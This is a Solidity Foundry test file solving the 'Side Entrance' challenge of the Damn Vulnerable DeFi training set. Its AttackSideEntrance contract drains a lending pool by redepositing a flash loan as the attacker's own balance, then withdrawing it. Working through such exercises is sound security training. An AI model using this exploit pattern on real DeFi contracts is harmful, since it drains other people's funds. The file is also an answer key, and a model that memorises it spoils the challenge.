// SPDX-License-Identifier: MIT
// Damn Vulnerable DeFi v4 (https://damnvulnerabledefi.xyz)
pragma solidity =0.8.25;

import {Test, console} from "forge-std/Test.sol";
import {SideEntranceLenderPool} from "../../src/side-entrance/SideEntranceLenderPool.sol";


contract SideEntranceChallenge is Test {
    address deployer = makeAddr("deployer");
    address player = makeAddr("player");
    address recovery = makeAddr("recovery");

    uint256 constant ETHER_IN_POOL = 1000e18;
    uint256 constant PLAYER_INITIAL_ETH_BALANCE = 1e18;

    SideEntranceLenderPool pool;

    modifier checkSolvedByPlayer() {
        vm.startPrank(player, player);
        _;
        vm.stopPrank();
        _isSolved();
    }

    /**
     * SETS UP CHALLENGE - DO NOT TOUCH
     */
    function setUp() public {
        startHoax(deployer);
        pool = new SideEntranceLenderPool();
        pool.deposit{value: ETHER_IN_POOL}();
        vm.deal(player, PLAYER_INITIAL_ETH_BALANCE);
        vm.stopPrank();
    }

    /**
     * VALIDATES INITIAL CONDITIONS - DO NOT TOUCH
     */
    function test_assertInitialState() public view {
        assertEq(address(pool).balance, ETHER_IN_POOL);
        assertEq(player.balance, PLAYER_INITIAL_ETH_BALANCE);
    }

    /**
     * CODE YOUR SOLUTION HERE
     */
    function test_sideEntrance() public checkSolvedByPlayer {
        AttackSideEntrance attackContract = new AttackSideEntrance(address(pool), player,recovery);
        attackContract.attack(ETHER_IN_POOL);
          
    }

    /**
     * CHECKS SUCCESS CONDITIONS - DO NOT TOUCH
     */
    function _isSolved() private view {
        assertEq(address(pool).balance, 0, "Pool still has ETH");
        assertEq(recovery.balance, ETHER_IN_POOL, "Not enough ETH in recovery account");
    }
}

contract AttackSideEntrance  {
    SideEntranceLenderPool public pool;
    address public player;
    address public recovery;
    constructor(address _pool, address _player, address _recovery) {
        pool = SideEntranceLenderPool(_pool);
        player = _player;
        recovery = _recovery;
    }



    function execute() external payable {
        // when flashloan call execute, the pool is already transfered money inside
        uint256 amount = msg.value;
        pool.deposit{value: amount}();

    }

    function attack(uint256 amount) external {
        //1. call flashloan which call the execute function to deposite
        pool.flashLoan(amount);
        // then withdraw , because protocol noted the balance
        pool.withdraw();  
        // finally send the money to recovery    
        (bool success, ) = recovery.call{value: amount}("");  
    }
      // to receive ETH from withdraw, then send to recovery
    receive() external payable {    
    }
    
}